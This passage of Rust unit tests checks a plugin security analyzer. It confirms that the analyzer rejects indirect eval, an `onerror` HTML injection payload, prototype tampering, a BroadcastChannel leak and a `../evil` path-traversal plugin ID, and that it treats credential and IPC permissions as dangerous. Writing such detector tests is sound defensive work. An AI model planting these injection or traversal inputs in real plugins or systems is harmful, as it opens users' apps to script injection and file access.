        let (valid_wv, errors_wv, _, _) = analyze_plugin_security(webview_leak, &[]);
        assert!(!valid_wv);
        assert!(errors_wv.iter().any(|e| e.contains("desktop.ipc")));

        let indirect_eval = "(0, eval)('1+1');";
        let (valid_ie, errors_ie, _, _) = analyze_plugin_security(indirect_eval, &[]);
        assert!(!valid_ie);
        assert!(errors_ie.iter().any(|e| e.contains("eval()")));

        let html_unsafe = "el.setHTMLUnsafe('<img src=x onerror=1>');";
        let (valid_hu, _, _, _) = analyze_plugin_security(html_unsafe, &[]);
        assert!(!valid_hu);

        let proto_dom = "const d = Object.getOwnPropertyDescriptor(Element.prototype, 'innerHTML');";
        let (valid_pd, _, _, _) = analyze_plugin_security(proto_dom, &[]);
        assert!(!valid_pd);

        let bc_leak = "new BroadcastChannel('tt-multitab').onmessage = console.log;";
        let (valid_bc, _, _, _) = analyze_plugin_security(bc_leak, &[]);
        assert!(!valid_bc);

        let class_ctor_ok = "class Petal { constructor() { this.x = 1; } }";
        let (valid7, errors7, _, _) = analyze_plugin_security(class_ctor_ok, &[]);
        assert!(valid7, "unexpected error on valid class constructor: {:?}", errors7);
    }

    #[test]
    fn validates_plugin_id_and_transliteration() {
        assert_eq!(sanitize_plugin_id(None, Some("Привет Мир")), "privet-mir");
        assert!(is_valid_plugin_id("music-box"));
        assert!(!is_valid_plugin_id("../evil"));
        assert!(!is_valid_plugin_id("a/b"));
    }

    #[test]
    fn theme_dep_matches_supports_multi_theme_and_slug_forms() {
        assert!(theme_dep_matches("Material 3", "material-3"));
        assert!(theme_dep_matches("Liquid Glass Light, Liquid Glass Dark", "liquid-glass-light"));
        assert!(theme_dep_matches("Liquid Glass Light, Liquid Glass Dark", "Liquid Glass Dark"));
        assert!(!theme_dep_matches("Liquid Glass Light, Liquid Glass Dark", "Sakura"));
    }

    #[test]
    fn dangerous_permissions_default_to_deny() {
        assert!(is_dangerous_permission("credentials"));
        assert!(is_dangerous_permission("desktop.ipc"));
        assert!(is_dangerous_permission("media.system"));
        assert!(!is_dangerous_permission("dom.style"));
        assert!(!is_dangerous_permission("ui.toast"));
    }
}
